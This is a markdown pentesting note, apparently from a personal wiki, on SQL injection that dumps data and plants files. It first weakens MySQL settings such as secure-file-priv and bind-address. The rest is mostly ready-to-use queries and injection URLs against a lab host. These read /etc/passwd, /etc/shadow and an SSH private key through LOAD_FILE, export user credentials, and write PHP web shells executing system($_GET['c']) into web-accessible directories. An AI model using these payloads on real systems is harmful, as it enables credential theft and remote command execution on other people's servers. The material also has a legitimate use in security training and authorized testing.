# Dumping Data Injection

## MySQL Configuration

- **Edit the MySQL configuration file:**   This file controls important server settings such as permitted file exports and network bindings.

```bash
vim /etc/mysql/mysql.conf.d/mysqld.cnf
```

> **Add or update the following settings under `[mysqld]` section:**  
> These values control data directory, socket, networking, and file security options.  
> - Setting `secure-file-priv=""` disables directory restriction for `INTO OUTFILE` and `LOAD_FILE`, making file dumping possible anywhere.  
> - Setting `bind-address=0.0.0.0` allows external hosts to connect, increasing exposure.
> - Leaving `symbolic-links=0` is a standard security precaution.

```bash
[mysqld]
pid-file	= /var/run/mysqld/mysqld.pid
socket		= /var/run/mysqld/mysqld.sock
datadir		= /var/lib/mysql
log-error	= /var/log/mysql/error.log
# disables restriction on file exports – security risk!
#secure-file-priv = /
secure-file-priv = ""

# By default we only accept connections from localhost

#bind-address	= 127.0.0.1
# allows remote access
bind-address	= 0.0.0.0

# Disabling symbolic-links is recommended to prevent assorted security risks
symbolic-links=0
```

- Restart the MySQL service after changes: Necessary for configuration updates to take effect.

```bash
systemctl restart mysql.service
```

- Connecting to MySQL remotely: This connects as root from another host; made possible due to the changed bind-address.

```bash
mysql -u root -h 192.0.2.31 -p
```

## Database Commands to Exploit Dumping Data Injection

> Basic navigation and queries in the `sqli_db` database.

- Switch to the target database

```sql
USE sqli_db;
```

- List all tables

```sql
SHOW TABLES;
```

- View all user data

```sql
SELECT * FROM users;
```

- Dumping entire users table to file: Exports all contents of `users` into a file readable by the attacker.

```sql
SELECT * FROM users INTO OUTFILE "/tmp/users.txt";
```

- Dumping a specific user row to file: Exports only the row with `id=1` to a file, often for targeting privileged accounts.

```sql
SELECT * FROM users WHERE id='1' INTO OUTFILE "/var/www/html/web-pentest/users.txt";
```

- Reading system files: Abusing `LOAD_FILE()` to exfiltrate sensitive OS files. Outputs system user info

```sql
SELECT LOAD_FILE("/etc/passwd");
```

- Writes to attacker-accessible location

```sql
SELECT LOAD_FILE("/etc/passwd") INTO OUTFILE "/tmp/passwd";
```

- Dumps password hashes (if user has necessary privilege)

```sql
SELECT LOAD_FILE("/etc/shadow") INTO OUTFILE "/tmp/shadow";
```

- Dumps SSH private key

```sql
SELECT LOAD_FILE("/home/labuser/.ssh/id_rsa") INTO OUTFILE "/tmp/id_rsa";
```

- Writing webshells to gain command execution:  Injects a PHP reverse shell or payload into world-writable or web-accessible directories. Creates a temp webshell

```sql
SELECT "<?php system($_GET['c'])?>" INTO OUTFILE "/tmp/rev_shell.php";
```

- Web-accessible backdoor

```sql
SELECT "<?php system($_GET['c'])?>" INTO OUTFILE "/var/www/html/webpen/shell.php";
```

- Combining data extraction with web shell writing: Uses UNION SELECT to drop PHP code and/or user data in an accessible file.

```sql
SELECT * FROM users WHERE id='1'
UNION ALL
SELECT 1,2,3,4,"<?php phpinfo() ?>" INTO OUTFILE "/tmp/phpinfo1.php";
```

### SQL Injection Payload Examples for Data Dumping and Web Shell Upload

> Payloads suitable for injection in vulnerable endpoints, directly exporting data or uploading shells.

```sql
' UNION ALL SELECT email,password,3,4,5 FROM users INTO OUTFILE "/tmp/users.txt" --+  -- Dump credentials to file
```

- Store dump in web-accessible folder

```sql
' UNION ALL SELECT email,password,3,4,5 FROM users INTO OUTFILE "/var/www/html/web-pentest/uploads/users.txt" --+
```

### Example URLs with Injection Payloads

> Sample URLs for error-based and UNION SELECT injection in web applications.  
> Each writes sensitive data or code to local files accessible by attackers.

```bash
http://192.0.2.31/web-pentest/error-based-string.php?id=-1' union all select 1,2,3,4,5 --+
```

```bash
http://192.0.2.31/web-pentest/error-based-string.php?id=-1' UNION ALL SELECT 1,LOAD_FILE("/etc/passwd"),3,4,5 INTO OUTFILE "/tmp/passwd.txt" --+
```

```bash
http://192.0.2.31/web-pentest/error-based-string.php?id=-1' UNION ALL SELECT 1,"<?php system($_GET['c'])?>",3 INTO OUTFILE "/tmp/shell.php" --+
```

```bash
http://192.0.2.31/web-pentest/error-based-string.php?id=-1' UNION ALL SELECT 1,2,3,4,"<?php phpinfo() ?>" INTO OUTFILE "/tmp/phpinfo.php" --+
```

```bash
http://192.0.2.31/web-pentest/error-based-string.php?id=-1' UNION ALL SELECT 1,2,3,4,"<?php phpinfo() ?>" INTO OUTFILE "/var/www/html/web-pentest/uploads/phpinfo.php" --+
```

## Related
- [[Out-of-Band-SQL-Injection-(OOB-SQLi)]] — uses file/DNS exfiltration
- [[Using-information_schema-for-SQL-Injection]] — locate data to dump
- [[Database-Enumeration]] — enumerate before dumping
- [[Sqlmap]] — automated data dumping
- [[SQL-Injection(SQLi)]] — core concept
